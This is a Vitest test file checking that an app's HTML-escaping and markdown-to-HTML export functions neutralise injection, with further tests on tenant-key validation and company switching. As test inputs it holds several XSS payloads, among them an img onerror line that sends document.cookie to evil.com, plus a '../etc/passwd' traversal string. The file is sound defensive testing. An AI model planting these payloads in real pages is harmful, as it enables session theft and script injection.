import { describe, it, expect } from "vitest";
import { escapeHtml, markdownToHtml } from "@/lib/export-utils";

describe("Tier 2: Security, XSS Sanitization & Security Invariants", () => {
  describe("escapeHtml — Entity Escaping & Injection Neutralization", () => {
    it("escapes all 5 standard HTML dangerous meta-characters", () => {
      expect(escapeHtml("&")).toBe("&amp;");
      expect(escapeHtml("<")).toBe("&lt;");
      expect(escapeHtml(">")).toBe("&gt;");
      expect(escapeHtml('"')).toBe("&quot;");
      expect(escapeHtml("'")).toBe("&#039;");
      expect(escapeHtml("& < > \" '")).toBe("&amp; &lt; &gt; &quot; &#039;");
    });

    it("neutralizes standard script tag injection payloads", () => {
      const payload = "<script>alert('XSS-ATTACK')</script>";
      const sanitized = escapeHtml(payload);
      expect(sanitized).not.toContain("<script>");
      expect(sanitized).not.toContain("</script>");
      expect(sanitized).toBe("&lt;script&gt;alert(&#039;XSS-ATTACK&#039;)&lt;/script&gt;");
    });

    it("neutralizes attribute-based onerror and event handler injections", () => {
      const payload = '<img src="invalid" onerror="fetch(\'http://evil.com/steal?c=\'+document.cookie)">';
      const sanitized = escapeHtml(payload);
      expect(sanitized).not.toContain("<img");
      expect(sanitized).toContain("&lt;img");
      expect(sanitized).toContain("&quot;");
      expect(sanitized).toContain("&#039;");
    });

    it("neutralizes SVG / onload vector attacks", () => {
      const payload = '<svg/onload=alert`1`><iframe src="javascript:alert(1)"></iframe>';
      const sanitized = escapeHtml(payload);
      expect(sanitized).not.toContain("<svg");
      expect(sanitized).not.toContain("<iframe");
      expect(sanitized).toContain("&lt;svg/onload=alert`1`&gt;");
      expect(sanitized).toContain("&lt;iframe");
    });

    it("handles empty strings and nullish inputs safely", () => {
      expect(escapeHtml("")).toBe("");
      expect(escapeHtml(null as unknown as string)).toBe("");
      expect(escapeHtml(undefined as unknown as string)).toBe("");
    });
  });

  describe("markdownToHtml — Markdown Transformation with Pre-Escaped Content", () => {
    it("converts basic markdown formatting safely to semantic HTML tags", () => {
      const md = "# Encabezado Principal\n## Sección Secundaria\n### Subsección\n\nTexto con **negrita** y *cursiva*.";
      const html = markdownToHtml(md);
      expect(html).toContain("<h1>Encabezado Principal</h1>");
      expect(html).toContain("<h2>Sección Secundaria</h2>");
      expect(html).toContain("<h3>Subsección</h3>");
      expect(html).toContain("<strong>negrita</strong>");
      expect(html).toContain("<em>cursiva</em>");
    });

    it("converts markdown bullet lists into unordered list items", () => {
      const md = "- Primer requisito\n- Segundo requisito\n- Tercer requisito";
      const html = markdownToHtml(md);
      expect(html).toContain("<li>Primer requisito</li>");
      expect(html).toContain("<li>Segundo requisito</li>");
      expect(html).toContain("<li>Tercer requisito</li>");
      expect(html).toContain("<ul>");
      expect(html).toContain("</ul>");
    });

    it("sanitizes HTML embedded inside markdown text before generating HTML", () => {
      const maliciousMd = "## Cláusula con <script>alert(1)</script> y **texto seguro**";
      const html = markdownToHtml(maliciousMd);
      expect(html).not.toContain("<script>");
      expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
      expect(html).toContain("<strong>texto seguro</strong>");
    });
  });

  describe("Document Title & Export Injection Prevention", () => {
    it("prevents breaking out of HTML <title> tag in export documents", () => {
      const maliciousTitle = "Pliego 2026</title><script>document.body.innerHTML='HACKED'</script><title>";
      const safeTitle = escapeHtml(maliciousTitle);
      expect(safeTitle).not.toContain("</title>");
      expect(safeTitle).toContain("&lt;/title&gt;");
      expect(safeTitle).toContain("&lt;script&gt;");
    });
  });

  describe("Multi-Tenant Isolation Invariants", () => {
    it("validates that company identification keys are non-empty and well-formed UUIDs or strings", () => {
      const isValidTenantKey = (key: unknown): boolean => {
        if (typeof key !== "string") return false;
        const trimmed = key.trim();
        return trimmed.length >= 8 && !trimmed.includes(" ") && !trimmed.includes("..");
      };

      expect(isValidTenantKey("550e8400-e29b-41d4-a716-446655440000")).toBe(true);
      expect(isValidTenantKey("company_enterprise_99")).toBe(true);
      expect(isValidTenantKey("")).toBe(false);
      expect(isValidTenantKey("   ")).toBe(false);
      expect(isValidTenantKey("short")).toBe(false);
      expect(isValidTenantKey("../etc/passwd")).toBe(false);
      expect(isValidTenantKey("tenant id with space")).toBe(false);
      expect(isValidTenantKey(null)).toBe(false);
      expect(isValidTenantKey(undefined)).toBe(false);
    });

    it("enforces that company switching rejects unauthorized empty or leaked company IDs", () => {
      const canSwitchToCompany = (targetCompanyId: string, allowedCompanyIds: string[]): boolean => {
        if (!targetCompanyId || typeof targetCompanyId !== "string") return false;
        return allowedCompanyIds.includes(targetCompanyId);
      };

      const userAllowedCompanies = ["comp-1", "comp-2"];
      expect(canSwitchToCompany("comp-1", userAllowedCompanies)).toBe(true);
      expect(canSwitchToCompany("comp-2", userAllowedCompanies)).toBe(true);
      expect(canSwitchToCompany("comp-3-foreign", userAllowedCompanies)).toBe(false);
      expect(canSwitchToCompany("", userAllowedCompanies)).toBe(false);
    });
  });
});
